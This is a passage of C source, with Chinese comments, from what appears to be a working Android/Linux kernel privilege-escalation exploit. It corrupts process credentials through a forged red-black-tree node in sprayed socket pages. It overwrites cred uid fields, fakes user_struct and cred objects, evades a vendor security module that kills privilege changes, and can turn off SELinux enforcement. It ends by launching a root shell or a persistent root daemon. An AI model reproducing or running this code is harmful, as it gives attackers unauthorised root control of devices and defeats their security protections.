		logf("[-] cred=%#llx 不是内核对象-> 不开打\n",
		     cred);
		goto out;
	}
	if (read_proc_uids(H, u) == 0)
		logf("[+] baseline Uid: %d %d %d %d\n", u[0], u[1], u[2], u[3]);

	/* 发数与顺序：见下面那段“发数与顺序”注释。 */
	/*
	 * ============ 发数与顺序 ============
	 *
	 * 顺序原则：默认 3 发都能用 /proc 回读；不可回读的（bset/user）必须
	 * 由【行为】判定（exec 后 CapEff / exec 会不会被杀），且只能显式 --creds 选。
	 *
	 *   S_UID    cred+0x04  -> /proc Uid[0]     uid + gid 一起（相邻 8 字节）
	 *   S_EUID   cred+0x14  -> /proc Uid[1]     euid + egid
	 *   S_FSUID  cred+0x1c  -> /proc Uid[3]     fsuid + fsgid（文件访问看这个）
	 *   S_SUID   cred+0x0c  -> /proc Uid[2]     suid + sgid
	 *
	 * 默认 3 发：UID -> EUID -> FSUID，足够让进程真正是 root（DAC 判定用的
	 * euid/fsuid 全 0）。--full 再加 suid；--only-uid 只打第一发。
	 *
	 * vr 那发（--with-vr）默认【不打】：
	 *   它不可回读，且实测清了也没用（holder 仍然在被 setuid syscall 时死）。
	 *   既然默认路径根本不调 setuid syscall，vr 就没有触发条件。
	 */
	if (g_with_sel && !g_no_sel)
		plan[np++] = S_SEL;
	if (g_with_vr && !g_no_vr)
		plan[np++] = S_VR;   /* 仅实验用：清 vr 钩子，无判据 */

	/* --only-uid / --no-euid 当作 --creds uid 的别名 */
	if (g_only_uid && !g_creds_given) {
		g_creds_mask = CR_UID;
		g_creds_given = 1;
	}
	if (!g_creds_given) {
		/*
		 * 【默认：uid + euid + fsuid，会 exec 时再加 user】
		 *
		 * 历史教训：2026-11-30 晚的默认是“uid -> euid -> fsuid”3 发，
		 * 实测 /proc 确实变成 0 0 2000 0，但 --post shell 的 execve
		 * 100% SIGKILL(9)。原因不是原语，是 vr.ko 判据②：
		 *
		 *     cred->user->uid == cred->uid
		 *
		 * 3 发只改了 cred->uid=0，cred->user 依旧指向真实
		 * user_struct（uid=2000）⇒ 2000 != 0 ⇒ FATAL。
		 *
		 * 所以只要后面会 exec（= 会走 install_exec_creds → commit_creds），
		 * 就必须把 cred->user 一起换成页内假 user_struct（mode 3），
		 * 它的 uid @ +0x50 读作 0，判据② 才能过。
		 * 这也是 2026-11-30 之前 `shell` / `caps` 两个入口能拿
		 * root shell 的真实原因。
		 *
		 * post=exit 不产生 cred 转换，就不打 mode 3（省一发、也不钉页）。
		 */
		g_creds_mask = CR_UID | CR_EUID | CR_FSUID;
		if (g_post != P_EXIT)
			g_creds_mask |= CR_USER;
		if (g_full)
			g_creds_mask |= CR_SUID;
	}
	/*
	 * 【顺序】user 必须放最后。
	 * 它指向我们喷洒页里的假 user_struct，那页的寿命由父进程的 socket
	 * 缓冲决定；越晚写，这个悬空指针暴露的时间越短。
	 * uid/euid/fsuid/bset 都是“写 0 + /proc 或行为可判”，先打。
	 */
	/*
	 * CR_FAKE 是【整块替换】：一发就把 uid/euid/suid/fsuid/caps/security
	 * 全换成页里的假 cred，再去逐字段零写不但浪费窗口，还会把假 cred
	 * 里本来就是 0 的字段当成“已经打过”。所以它与其余 id 字段互斥。
	 */
	if (g_creds_mask & CR_FAKE) {
		unsigned int drop = g_creds_mask & (CR_UID | CR_EUID |
						     CR_FSUID | CR_SUID |
						     CR_BSET | CR_USER);

		if (drop) {
			g_creds_mask &= ~drop;
			logf("[*] CR_FAKE 与逐字段写互斥：忽略 mask %#x，只留 %#x\n",
			     drop, g_creds_mask);
		}
	}
	if ((g_creds_mask & CR_FAKE) && !getenv("PD2304_EXPERIMENTAL")) {
		logf("\n[-] --creds cred目前是【实验性】的，默认拒绝执行。\n");
		logf("[-] 2026-12-02 实测：5 次 5 死机。三条硬障碍：\n");
		logf("[-]   ① 只换 task->cred，没换 task->real_cred。\n");
		logf("[-]      commit_creds() 开头就是 BUG_ON(task->cred != old)，\n");
		logf("[-]      old = task->real_cred。所以任何 exec/setresuid 都直接 BUG。\n");
		logf("[-]   ② rb_erase 的 __rb_change_child 会顺手把 cred+0x08 砸成\n");
		logf("[-]      target，pc 落在 cred 里就躲不开。\n");
		logf("[-]   ③ 假 cred 里 user_ns / ucounts / group_info 是硬编码别名，\n");
		logf("[-]      错一个就在第一次 capable() 上崩，而没有任何回读能提前发现。\n");
		logf("[-] 旁路：\n");
		logf("[-]   pd2304plant shell  -> uid=0，无 cap\n");
		logf("[-] 想继续实验：PD2304_EXPERIMENTAL=1 再加 --creds cred\n");
		return 2;
	}
	if (g_creds_mask & CR_FAKE) {
		/*
		 * 伪造 cred 的写入点是 task+0x798。
		 * 【这是全程序唯一一个未经 /proc 回读验证的写入点】：
		 * cred 地址有 /proc 回读（uid 一变就能看到），task 地址没有。
		 * 2026-12-02 的 5 次死机全部是 --creds cred，且都停在
		 *   [spray] ...
		 * 之后、[+] plantN reaped 之前 —— 也就是 waitpid 里的
		 * cleanup_timers/rb_erase。两种可能：
		 *   a) task 地址不对，*(task+0x798) 写进了无关内存；
		 *   b) 写入本身对，但后面还有一次 timerqueue_del 踩到了被污染的树。
		 * 所以这里只打一发，并把 post 强制换成 forkexec
		 * （直接 exec 必吃 commit_creds 里的 BUG_ON）。
		 */
		logf("[!] --creds cred：写入点是 task+0x798 = %#llx\n",
		     task + OFF_TASK_CRED);
		logf("[!] 这个地址没有 /proc 判据，唯一的验证是“后面还活着”。\n");
		if (g_post == P_SHELL || g_post == P_SETID) {
			g_post = P_FORKEXEC;
			logf("[!] post 自动改为 forkexec\n");
		}
	}
	/*
	 * 【2026-11-30 实测：--creds rootuser 必死，原因已定性】
	 *
	 * 证据：
	 *   build=fix5 四发版：plant1/2/3（pc=0）全部 reaped status=0x9，
	 *                       plant4（pc=root_user）停在 [reap] 之后不再输出
	 *   build=fix7 单发版：one --what uroot 一发就停在同一个位置
	 *   => 与“第几发”“累积”无关，是 pc 的取值本身。
	 *
	 * 机制（5.15.197 源码，与 6.1/6.12 逐字相同）：
	 *   rb_erase_cached() 在真的摘节点之前先干这一句：
	 *       if (root->rb_leftmost == node)
	 *               leftmost = root->rb_leftmost = rb_next(node);
	 *   我们的 payload 是 rb_left=target、rb_right=0，又是队列里唯一的节点，
	 *   所以必然走这句。rb_next 在 rb_right==0 时返回 rb_parent(node)
	 *   = pc & ~3：
	 *       pc = 0         -> rb_leftmost = NULL     -> getnext()=NULL，安全
	 *       pc = 页内地址   -> rb_leftmost = 页内地址   -> 页被钉着，安全
	 *       pc = root_user -> rb_leftmost = root_user -> timerqueue_getnext()
	 *           把 root_user 当 timerqueue_node*，container_of 成 k_itimer*
	 *           （= root_user-0x78），随后读 expires/task 等字段，
	 *           把 .data 里的无关字节当指针用 -> 崩。
	 *
	 *   【硬规则】pc 只能是 0，或者【我们自己钉住的那一页里的地址】。
	 *   这也正是参考实现只用两种 pc 的原因：零写（pc=0）和
	 *   页内假对象（pc=page+off，页由父进程钉着）。
	 *
	 * 想真的把 cred->user 指到静态 root_user，唯一的路是让 rb_leftmost != node：
	 * 在同一 timerqueue 里再 arm 一个更早到期的 timer，使 victim 不是最左。
	 * 代价是多节点的删除顺序要重新推，风险远大于收益
	 * （我们已经有 pd2304pin 钉页，不需要静态对象）。
	 *
	 * 所以默认封死。确实要重试：
	 *   PD2304_UROOT=1 pd2304plant one --what uroot
	 */
	if (g_creds_mask & CR_UROOT) {
		const char *e = getenv("PD2304_UROOT");

		if (!e || !*e || !strcmp(e, "0")) {
			logf("[!] --creds rootuser 暂封\n");
			logf("[!]   要实现“shell 不依赖喷洒页”，用已验证的路：\n");
			logf("[!]   --creds uid,euid,fsuid,user --post shell\n");
			logf("[!]   \n");
			logf("[!]   确要重试：PD2304_UROOT=1 ...\n");
			g_creds_mask &= ~CR_UROOT;
		}
	}
	if ((g_creds_mask & CR_USER) && (g_creds_mask & CR_UROOT)) {
		logf("[*] user 与 rootuser 同时给出：后者覆盖前者，只打 rootuser\n");
		g_creds_mask &= ~CR_USER;
	}
	if (g_creds_mask & CR_UID)	plan[np++] = S_UID;
	if (g_creds_mask & CR_EUID)	plan[np++] = S_EUID;
	if (g_creds_mask & CR_FSUID)	plan[np++] = S_FSUID;
	if (g_creds_mask & CR_SUID)	plan[np++] = S_SUID;
	if (g_creds_mask & CR_BSET)	plan[np++] = S_BSET;
	if (g_creds_mask & CR_USER)	plan[np++] = S_USER;
	if (g_creds_mask & CR_UROOT)	plan[np++] = S_UROOT;
	if (g_creds_mask & CR_CAPEFF)	plan[np++] = S_CAPEFF;
	if (g_creds_mask & CR_FAKE)	plan[np++] = S_FAKE;
	if (!np) {
		logf("[-] --creds 里一个可打的字段都没有\n");
		goto out;
	}
	/*
	 * ============ vr.ko 判据② 前置闸门 ============
	 *
	 * 反汇编结论（docs/05-STATUS-20261128.md §7.26.6）：
	 *
	 *     v2 = cred->uid;
	 *     if (v2 && cred->euid) return 0;          // 两个都非 0 -> 不管
	 *     if (!cred->user) goto FATAL;
	 *     if (cred->user->uid == v2                // ★ 自一致性
	 *         && !(caps >> 41) && keyring 干净
	 *         && !(task+0x3e & 0x20)) return 0;
	 *     FATAL: SIGKILL(9)
	 *
	 * 它只在【凭证转换】上跑（commit_creds）：execve 的 install_exec_creds、
	 * 真正改变值的 setresuid 都算；裸内存写 cred 不算。
	 *
	 * 所以“写了 cred+0x04=0 然后又 exec”是必死组合：uid=0 而
	 * cred->user->uid 还是 2000。这个闸门就是为了不再白白撞那一次。
	 */
	{
		int will_convert = (g_post == P_SH || g_post == P_TRUE ||
				    g_post == P_LOWER || g_post == P_SHELL ||
				    g_post == P_SETID || g_post == P_ROOTD ||
				    g_post == P_FORKEXEC);

		if (will_convert && (g_creds_mask & CR_UID) &&
		    !(g_creds_mask & (CR_USER | CR_UROOT)) &&
		    !(g_creds_mask & CR_FAKE)) {
			logf("\n[-] 拒绝执行：计划里有 cred+0x04(uid=0)，\n");
			logf("[-] 但没有 cred+0x80(user)，而 post=%s 会产生凭证转换。\n",
			     post_name());
			logf("[-] vr.ko 判据②：cred->user->uid(2000) != cred->uid(0)\n");
			logf("[-]   -> FATAL -> SIGKILL(9)，每一次 exec 都会死。\n");
			logf("[-] 正确做法：\n");
			logf("[-]      pd2304plant shell     \n");
			logf("[-]      pd2304plant caps      \n");
			logf("[-]   或显式：\n");
			logf("[-]      pd2304plant root --creds uid,euid,fsuid,user --post shell\n");
			logf("[-] 退路：\n");
			logf("[-]      pd2304plant root --creds euid,fsuid --post shell\n");
			logf("[-]      => /proc 显示 2000 0 2000 0，exec 放行\n");
			logf("[-] 只想要 5 秒存活 / 取证： --post exit\n");
			return 2;
		}
	}
	logf("[+] creds mask = %#x（bset=%d user=%d）\n", g_creds_mask,
	     !!(g_creds_mask & CR_BSET), !!(g_creds_mask & CR_USER));
	logf("[+] 计划 %d 发：", np);
	for (int i = 0; i < np; i++)
		logf("%s%s", i ? "  ->  " : "", st[plan[i]].what);
	logf("\n");

	for (int i = 0; i < np; i++) {
		int k = plan[i];
		unsigned long long tgt;
		int ok = 0;

		/* S_UROOT 的写入值必须是 root_user，而不是本页的 node */
		g_uroot_pc = (k == S_UROOT);
		/*
		 * 每多发一轮 = 多一个悬挂节点 = 多一颗雷。
		 * S_FAKE 只打一发：它的 payload 已经有硬回读判据，
		 * 重打只会让雷的数量翻倍。
		 */
		int tries = (k == S_VR) ? (g_vr_tries > 0 ? g_vr_tries : 1)
					: ((k == S_FAKE || k == S_UROOT) ? 1 : 3);

		if (st[k].alias == 1)
			tgt = (ALIAS_SELINUX_STATE + (unsigned long long) (long long) g_sel_off);
		else if (st[k].alias == 2)
			tgt = ALIAS_SYS_EXIT_FUNCS;
		else if (st[k].alias == 3)
			tgt = task + st[k].off;	/* task->cred */
		else
			tgt = cred + st[k].off;

		logf("\n--- [%d/%d] %s ---\n  target=%#llx  tries=%d\n", i + 1, np,
		     st[k].what, tgt, tries);
		/*
		 * user 那一发写完马上就要 exec，所以从这一发开始把喷洒页钉住：
		 * cred->user 指着页里的假 user_struct，页早回收就是 UAF。
		 */
		if (k == S_USER || k == S_FAKE)
			g_hold_pages = 1;
		for (int a = 0; a < tries && !ok; a++) {
			if (stage_write(tgt, st[k].wmode, st[k].what, raw, 1, NULL) != 0)
				break;
			if (k == S_FAKE) {
				unsigned long long eff = 0, prm = 0, bnd = 0;
				int seen = 0;

				/*
				 * 这一发是【可回读】的，而且判据比逐字段写更硬：
				 *   /proc/<pid>/status 的 Uid 四段直接来自
				 *   cred->uid/gid/suid/sgid/euid/egid/fsuid/fsgid，
				 *   CapEff/CapPrm 来自 cred->cap_effective/permitted。
				 * 换成功 = Uid 0 0 0 0 且 CapEff 满。
				 */
				for (int t = 0; t < 40; t++) {
					if (read_proc_uids(H, u) == 0 &&
					    read_proc_caps(H, &eff, &prm, &bnd) == 0) {
						seen = 1;
						if (u[0] == 0 && u[1] == 0 &&
						    u[2] == 0 && u[3] == 0 &&
						    (eff & FULLCAP) == FULLCAP) {
							ok = 1;
							break;
						}
					} else if (t >= 3) {
						holder_gone = 1;
						break;
					}
					usleep(10000);
				}
				if (seen)
					logf("  Uid: %d %d %d %d  CapEff=%#llx "
					     "CapPrm=%#llx CapBnd=%#llx\n",
					     u[0], u[1], u[2], u[3], eff, prm, bnd);
			} else if (st[k].chk < 0) {
				if (st[k].alias == 1) {
					int ev = selinux_enforce();

					logf("  enforce=%d\n", ev);
					ok = (ev == 0);
				} else if (k == S_BSET) {
					logf("  （不可回读：cap_bset 没有用户态判据，"
					     "真正的判据是 exec 后 CapEff 为 0）\n");
					ok = 1;
				} else if (k == S_USER) {
					logf("  （不可回读：cred->user 没有用户态判据，"
					     "真正的判据是后面 exec 会不会被杀）\n");
					ok = 1;
				} else if (k == S_CAPEFF) {
					unsigned long long ce = 0, cp = 0, cb = 0;

					/*
					 * 这个字段【可回读】：cap_effective 同时就是
					 * /proc/<pid>/status 的 CapEff（__task_cred 读 real_cred，
					 * 而没 exec 过的进程 cred == real_cred，同一块对象）。
					 */
					if (H > 0 && read_proc_caps(H, &ce, &cp, &cb) == 0) {
						logf("  CapEff=%#llx CapBnd=%#llx\n", ce, cb);
						if (ce & (1ULL << 16)) {
							logf("  [OK] CapEff 含 CAP_SYS_MODULE(16)："
							     "init_module 的门开了\n");
							ok = 1;
						} else if (ce) {
							logf("  [!] CapEff=%#llx 非 0 但没有 bit16："
							     "偏移或落点不对\n", ce);
							ok = 0;
						} else {
							logf("  [-] CapEff=0：这一发没落\n");
							ok = 0;
						}
					} else {
						logf("  [?] 读不到 holder 的 CapEff\n");
						ok = 1;
					}
				} else if (k == S_UROOT) {
					logf("  （不可回读：取决于 ALIAS_ROOT_USER=%#llx 是否真的"
					     "是 root_user）\n", ALIAS_ROOT_USER);
					logf("  （附带写：root_user+0x08 = epoll_watches.count 被写成"
					     "cred+0x80，负值被 sum_positive 夹到 0，不致命）\n");
					logf("  判据是：uid=0 之后 execve 能不能活，以及父进程退出后"
					     " shell 还能不能用\n");
					ok = 1;
				} else {
					/* vr 那一发：不可回读，且没有廉价代理人 */
					logf("  \n");
					ok = 1;
				}
			} else {
				int got = 0, gone = 0;

				/*
				 * 这里必须把“写没中”和“holder 死了”分开：
				 *   read 成功但字段不是 0  -> 原语没中（地址对但 rb_erase 没碰）
				 *   read 连续失败           -> 进程不在了（写入把 cred 写坏/被清）
				 * 两种情况的下一步完全不同，不能都叫“没落地”。
				 */
				for (int t = 0; t < 40; t++) {
					if (read_proc_uids(H, u) == 0) {
						if (u[st[k].chk] == 0) {
							got = 1;
							break;
						}
					} else if (t >= 3) {
						gone = 1;
						break;
					}
					usleep(10000);
				}
				if (gone) {
					holder_gone = 1;
					logf("  [!] 写完 %s 后 holder 就消失了\n",
					     st[k].what);
				} else {
					if (read_proc_uids(H, u) == 0)
						logf("  Uid: %d %d %d %d\n", u[0], u[1],
						     u[2], u[3]);
					ok = got;
				}
			}
			if (!ok)
				logf("  [!] 没落地，重打\n");
		}
		g_uroot_pc = 0;	/* 只对 S_UROOT 生效，出了这一发立刻复位 */
		if (!ok) {
			if (holder_gone) {
				logf("[-] holder 在写 %s 之后就不在了\n", st[k].what);
				logf("[-] 注意：本次全程没发 setuid 系 syscall，所以不是 vr 对提权的反应。\n");
				logf("[-] 最可能：这个偏移在 0xc0 字节的 cred 上不属于 uid 字段，\n");
				logf("[-] 写零把相邻的指针/引用计数干掉了 -> 内核收尾时就地崩。\n");
				logf("[-] 先用 ./pd2304plant root --only-uid 确认 0x04 那一发能稳定落地。\n");
			} else {
				logf("[-] %s 没落地，停\n", st[k].what);
			}
			/* 不能 goto out：那会退出进程 -> 僵尸被 reap -> panic */
			hold_forever("这一发没命中");
		}
		logf("  [OK]\n");
	}
	/*
	 * ===== 先看这一发到底有没有落到 uid 上 =====
	 *
	 * holder 从进 root 分支就阻塞在 read(3) 上，所以【任何提权之前】它的
	 * /proc/<pid>/status 随时可读。于是顺序是：
	 *   1) 读 /proc 确认 cred->uid 真的变 0（内核观点，不是猜）
	 *   2) 才发唤醒字节：'G' = 允许提权，'Q' = 只报告不提权
	 * 这样“写没中”和“被 vr.ko 拦了”永远分得开。
	 */
	{
		char pst = '?';

		if (read_proc_state(H, u, &pst) == 0)
			logf("[root] 全部直写后 内核态 Uid: %d %d %d %d  State=%c\n",
			     u[0], u[1], u[2], u[3], pst);
		else
			logf("[root] [!] 读不到 /proc/%d/status\n",
			     (int) H);

		if ((g_creds_mask & CR_UID) && u[0] != 0) {
			logf("\n[-] cred+0x04 没变 0 -> 这一发没中，不再往下打\n");
			logf("[-] 上面 stage 行会告诉你原语是否 ok；地址对了就是原语没中\n");
			(void) write(go_fd, "Q", 1);
			close(go_fd);
			go_fd = -1;
			rc = 4;
			goto out;
		}
		if (g_creds_mask & CR_UID)
			logf("[+] cred->uid/gid = 0 已落地\n");
		else if (g_creds_mask & CR_FAKE)
			logf("[+] task->cred 已换成页内假 cred（Uid 0 0 0 0 + CapEff 满，"
			     "内核 /proc 回读）\n");
		else
			logf("[+] 本次没选 uid，跳过 uid==0 判据\n");
	}
	/*
	 * ===== 唤醒 holder：只让它报告，【不发任何 setuid 系 syscall】 =====
	 *
	 * 这一行是整个方案的关键。之前发 'G' 让它 setresuid(0,0,0)，
	 * 结果两次实测都是“一调就消失” —— vr.ko 盯的就是那个 syscall。
	 * 现在数据已经全部直写完毕，根本不需要再调它。
	 *
	 * 'Q' = 只报告不提权；holder 拿到 'Q' 就直接进 5 秒观察窗。
	 */
	{
		logf("[+] 发 'Q' 给 holder（不提权：cred 已经直写到位，"
		     "调 setresuid 只会去撞 vr.ko）\n");
		if (write(go_fd, "Q", 1) != 1)
			logf("[!] wake write failed\n");
		close(go_fd);
		go_fd = -1;
	}
	/* ---------- 三段报告 + 5 秒观察窗 ---------- */
	{
		struct child_report r1, r2, r3;
		int polls = 0, died = 0, stuck = 0, got3 = 0;

		if (read_st_stage(st_fd, &r1, 3000, 1) == 0)
			logf("[root] holder#1 报告：写之后、提权之前 uid=%d euid=%d\n",
			     r1.uid, r1.euid);
		else
			logf("[root] [!] 没收到 holder#1 报告\n");

		if (read_st_stage(st_fd, &r2, 4000, 2) == 0) {
			if (r2.setuid_ret == -2)
				logf("[root] holder#2：未提权"
				     " uid=%d euid=%d\n", r2.uid, r2.euid);
			else
				logf("[root] holder#2：setresgid=%d/%d setresuid=%d/%d "
				     "uid=%d euid=%d\n", r2.setgid_ret,
				     r2.setgid_errno, r2.setuid_ret, r2.setuid_errno,
				     r2.uid, r2.euid);
		} else {
			logf("[-] 没收到 holder#2 -> 它在提权那一刻消失了\n");
			died = 1;
			/*
			 * 这个分支的含义非常确定：uid 已经写成 0（上面 /proc 回读过了），
			 * holder 在调 setresuid 之前还活得好好的，一调就没了。
			 * 那就是 vr 那一发【没落到】__tracepoint_sys_exit.funcs 上。
			 *
			 * 不可能是别的原因：
			 *   - uid 写已经验过，不是地址错；
			 *   - setresuid(0,0,0) 在 uid==0 时是合法 DAC 操作，不会自己失败；
			 *   - 进程不是自己退出，是直接消失。
			 */
			logf("[root] [!] 诊断：uid 写已落地，被杀在 setresuid -> "
			     "vr 那一发没中\n");
		}

		/*
		 * ===== 5 秒存活观察窗（用户要看的就是这个）=====
		 *
		 * 每 250ms 采一次 /proc/<pid>/status，同时看 Uid 和 State：
		 *   读不到     -> 进程没了
		 *   State=T    -> 被冻住（vr.ko 的 STOP 形态）
		 *   一直是 S/R -> 真活着
		 * 20 次采样全过才叫“活过 5 秒”。
		 */
		if (!died) {
			logf("\n[+] 观察 5 秒（每 250ms 采样 /proc/%d/status）...\n",
			     (int) H);
			for (int i = 0; i < 20; i++) {
				char pst = '?';

				usleep(250000);
				if (read_proc_state(H, u, &pst) != 0) {
					died = 1;
					logf("[root]   %4dms: 进程不在了\n", (i + 1) * 250);
					break;
				}
				polls++;
				if (pst == 'T' || pst == 't') {
					stuck = 1;
					logf("[root]   %4dms: State=%c 被冻住\n",
					     (i + 1) * 250, pst);
					break;
				}
				if (i == 0 || i == 9 || i == 19)
					logf("[root]   %4dms: Uid %d %d %d %d  State=%c\n",
					     (i + 1) * 250, u[0], u[1], u[2], u[3], pst);
			}
		}
		if (read_st_stage(st_fd, &r3, 2500, 3) == 0) {
			got3 = 1;
			logf("[root] holder#3：活过 5 秒，uid=%d euid=%d\n", r3.uid,
			     r3.euid);
		}
		close(st_fd);
		st_fd = -1;
		post_ok = (polls >= 20 && got3);

		if (!post_ok) {
			logf("\n[-] 没活满 5 秒：%s\n",
			     died ? "进程消失" :
			     stuck ? "State=T 被冻住" :
			     "没收到最终报告");
			logf("[-] 这很重要：本次全程【未发任何 setuid 系 syscall】，\n");
			logf("[-] 所以不是 vr.ko 对提权的反应，是另一回事。看三处：\n");
			logf("[-]   1) holder#2 有没有回报\n");
			logf("[-]   2) 写 euid/fsuid 的那几发是不是把 cred 写坏了\n");
			logf("[-]   3) dmesg / tombstone 里有没有 selinux denial\n");
			rc = 3;
			goto out;
		}
		logf("\n[+] 四元组对照：Uid: %d %d %d %d\n",
		     u[0], u[1], u[2], u[3]);
		if (u[0] == 0 && u[1] == 0 && u[2] == 0 && u[3] == 0)
			logf("[+] PROVEN #2: uid=euid=suid=fsuid 全 0"
			     "\n");
		else
			logf("[i] 不是全 0 是正常的：suid / sgid默认不打。\n"
			     "[i] 它只在 setuid() 恢复时用，而本程序全程不发 setuid 系 syscall。\n"
			     "[i] 要四段全 0 就加 --full。\n"
			     "[i] 关键不是四段全 0，而是：uid==0 且 cred->user->uid==0。\n");
		logf("[+] PROVEN #3: 全程未发 setuid 系 syscall，且过了 5 秒仍存活\n");
	}

	/* holder 接下来按 --post 做最后一步，等它退出把结果收下来 */
	{
		int wst = 0, reaped = 0;

		logf("[root] 5 秒已过，holder 现在执行 post=%s\n", post_name());
		for (int i = 0; i < 400; i++) {
			pid_t w;

			/*
			 * post=shell / rootd 下 holder 本来就不会退出（前者是前台
			 * shell，后者是常驻守护），在这里白等 4 秒没意义。
			 * 直接下去，用阻塞 waitpid / 探活判断它的真实状态。
			 */
			if (g_post == P_SHELL || g_post == P_ROOTD ||
			    g_post == P_FORKEXEC)
				break;
			w = waitpid(H, &wst, WNOHANG);
			if (w == H || (w < 0 && errno != EINTR)) {
				reaped = 1;
				break;
			}
			usleep(10000);
		}
		if (!reaped) {
			if (g_post == P_SHELL || g_post == P_FORKEXEC) {
				int wst = 0;
				pid_t w;
				pid_t pin2 = -1;

				logf("\n[root] post=%s：交互 shell 已在前台"
				     "（holder pid=%d，%s=0）\n", post_name(), (int) H,
				     (g_creds_mask & CR_UID) ? "uid" : "euid");
				/*
				 * 【2026-11-30 补：shell 路径也要钉页】
				 *
				 * cred->user 指向喷洒页里的假 user_struct，那一页在 g_pool[] 的
				 * socket 缓冲里。本进程一旦退出（adb 断 / 被 kill / waitpid 返回），
				 * fd 全关 -> 页回 buddy -> shell 下一次 free_uid()/get_uid() 就是 UAF。
				 *
				 * rootd 路径早就有 spawn_pinner()，shell 路径之前漏了。
				 * pinner 是 setsid 的脱离进程，只握 fd，所以它跟 shell 解耦：
				 *   shell 退出 -> pinner 仍握着页（浪费一点内存，无害）
				 *   本进程退出 -> pinner 仍握着页（shell 继续可用）
				 * 不需要任何新的内核写，不碰 rb_erase。
				 */
				if (g_creds_mask & CR_USER) {
					pin2 = spawn_pinner(H);
					if (pin2 > 0)
						logf("[root] 钉页进程 pid=%d：\n"
						     "[root]   即使本进程被 kill，那一页也不会回收，shell 继续可用。\n",
						     (int) pin2);
				} else if (g_creds_mask & CR_UROOT) {
					logf("[root] cred->user 指向静态对象，不需要钉页\n");
				} else {
					logf("[!] 本次没打 user：cred->user 仍是真 user_struct(2000)，\n"
					     "[!]   后续 exec 会吃 vr 判据①，但不会 UAF\n");
				}
				do {
					w = waitpid(H, &wst, 0);
				} while (w < 0 && errno == EINTR);
				H = -1;
				if (w > 0) {
					if (WIFSIGNALED(wst)) {
						logf("[!] shell 被信号 %d 杀掉\n",
						     WTERMSIG(wst));
						if (WTERMSIG(wst) == 9) {
							logf("[!] SIGKILL(9) = vr.ko 的凭证转换钩子"
							     "。\n");
							if ((g_creds_mask & CR_USER))
								logf("[!] 本次打了 user，所以判据①不成问题。\n"
								     "[!] 那就看 ③ caps、\n"
								     "[!] ④ thread_keyring、\n"
								     "[!] ⑤ task+0x3e bit5。\n"
								     "[!] 最可能：mode 3 那一发没中（它不可回读，\n"
								     "[!] 程序无法自检）-> 重跑一次，或先跑 selinux。\n");
							else
								logf("[!] 本次没打 user：cred->uid(%d) 与真实 "
								     "user_struct.uid(2000) 不一致，\n"
								     "[!] 判据① 必然失败。加 user：\n"
								     "[!]   pd2304plant root --creds uid,euid,fsuid,user --post shell\n",
								     u[0]);
						}
					}
					else
						logf("[root] shell 正常退出 exit=%#x\n",
						     wst);
				}
				rc = 0;
				goto out;
			}
			if (g_post == P_ROOTD) {
				pid_t pin = -1;
				int up = 0, died = 0;

				/*
				 * 先钉页，再等 daemon 起来。顺序无所谓（父进程此刻还
				 * 握着那些 fd），但先 fork 会早一点把责任交出去。
				 */
				if (g_creds_mask & CR_USER) {
					pin = spawn_pinner(H);
					logf("\n[root] 钉页进程 pid=%d"
					     "\n",
					     (int) pin);
				} else if (g_creds_mask & CR_UROOT) {
					logf("\n[root] cred->user = 静态 root_user，不需要钉页进程\n");
				} else {
					logf("\n[!] 没选 --creds user：daemon 能起来，"
					     "但它 fork 的 sh 一 exec 就会被 vr 判\n");
				}
				for (int i = 0; i < 50 && !up && !died; i++) {
					pid_t w;

					usleep(100000);
					up = rootd_probe();
					if (up)
						break;
					w = waitpid(H, NULL, WNOHANG);
					if (w == H || (w < 0 && errno == ECHILD))
						died = 1;
				}
				if (up) {
					logf("[+] rootd 已就绪（abstract:%s）\n",
					     ROOTD_NAME);
					logf("    交互 shell ： /data/local/tmp/pd2304plant su\n");
					logf("    单条命令   ： /data/local/tmp/pd2304plant su -c \"id\"\n");
					logf("    停止 daemon： /data/local/tmp/pd2304plant rootd-stop\n");
					if (pin > 0)
						logf("    钉页进程 %d：daemon 退出后它会自己退出\n",
						     (int) pin);
					H = -1;	/* 不要再到 out: 里 kill 掉它 */
					rc = 0;
				} else {
					logf("[-] rootd 没起来：%s\n",
					     died ? "holder 自己退了"
						  "（多半是 bind 失败 / EADDRINUSE，"
						  "先跑 rootd-stop）" : "超时");
					if (died)
						H = -1;
					rc = 5;
				}
				goto out;
			}
			logf("[root] holder 4s 内没退出\n");
			rc = 0;
			goto out;
		}
		H = -1;
		if (WIFSIGNALED(wst)) {
			logf("[!] holder 在 post=%s 时被信号 %d 杀掉\n",
			     post_name(), WTERMSIG(wst));
			logf("[!]   -> 这一步发生了凭证转换，vr 的钩子就在这里\n");
		} else {
			logf("[root] holder 正常退出 exit=%#x（post=%s，没被杀）\n",
			     wst, post_name());
		}
	}
	rc = 0;
out:
	if (go_fd >= 0)
		close(go_fd);
	if (st_fd >= 0)
		close(st_fd);
	if (H > 0) {
		int wst = 0;

		kill(H, SIGKILL);
		for (int i = 0; i < 100; i++) {
			pid_t w = waitpid(H, &wst, WNOHANG);

			if (w == H || (w < 0 && errno != EINTR))
				break;
			usleep(5000);
		}
	}
	return rc;
}

/*
 * ============ mode 2 的读回自查（不解引用任何内核地址）============
 *
 * 为什么需要它：
 *   fake 写完只能靠“child 的 uid 变了没”这一个间接判据。但 uid 不变
 *   有两种完全不同的原因：
 *     (a) 写确实发生了，但 target 不是 cred —— 泄漏的地址错
 *     (b) 写根本没发生 —— rb_erase 没走到我们伪造的 node
 *   之前一直分不开，所以每轮都在猜。
 *
 * 原理（build_payload_all 的布局）：
 *   node+0x00 = node            （__rb_parent_color，自指）
 *   node+0x08 = 0               （rb_right，原本是 0）
 *   node+0x10 = target          （rb_left）
 * rb_erase Case 2 之后：
 *   *(target) = node            （写入点，页外，读不了）
 *   node->rb_right = target     （★ 页内，可读回）
 * 于是页内一定出现【相邻两个 8 字节都是 target】这种签名 ——
 * payload 本身上没有任何地方是相邻重复的 target（c+0x08是0，
 * c+0x18 是 0xffffffff00000000）。
 *
 * 用 MSG_PEEK：必须保留 socket 缓冲，否则页回 buddy，
 * task->cred 就指向一个已释放的页（UAF）。
 */
static int m2_readback(unsigned long long target, unsigned long long node,
		       size_t expect_off)
{
	unsigned char *rb = malloc(SEND_LEN + 64);
	int found = 0, scanned = 0;
	int nland = 0;
	long delta = 0;
	int have_delta = 0;

	if (!rb)
		return -1;
	for (int i = 0; i < g_pool_n; i++) {
		ssize_t r = recv(g_pool[i][1], rb, SEND_LEN,
				 MSG_PEEK | MSG_DONTWAIT);
		ssize_t o;

		if (r < 32)
			continue;
		scanned++;
		/*
		 * 【落点测量】node 是本页内唯一的地址值（payload 只在
